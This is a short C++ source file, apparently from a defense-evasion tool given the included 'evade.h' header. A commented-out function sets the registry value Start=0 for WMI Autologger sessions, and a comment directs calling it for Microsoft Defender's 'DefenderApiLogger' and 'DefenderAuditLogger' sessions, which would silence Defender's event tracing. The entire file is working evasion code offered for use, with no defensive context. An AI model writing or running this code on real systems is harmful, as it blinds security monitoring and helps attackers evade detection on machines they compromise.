#include <windows.h>
#include <iostream>
#include "evade.h"
/*
bool DisableAutoLogger(const wchar_t* sessionName) {
    std::wstring subKey = L"SYSTEM\\CurrentControlSet\\Control\\WMI\\Autologger\\";
    subKey += sessionName;

    DWORD startValue = 0;
    LSTATUS status = RegSetKeyValueW(HKEY_LOCAL_MACHINE,subKey.c_str(),L"Start",REG_DWORD,&startValue,sizeof(startValue));

if (status != ERROR_SUCCESS) {
        std::wcerr << L"Failed to update " << sessionName << L". Error code: " << status << std::endl;
        return false;
    }

    std::wcout << L"Successfully set Start=0 for " << sessionName << std::endl;
    return true;
}
*/

// call DisableAutoLogger(L"DefenderApiLogger") and DisableAutoLogger(L"DefenderAuditLogger")

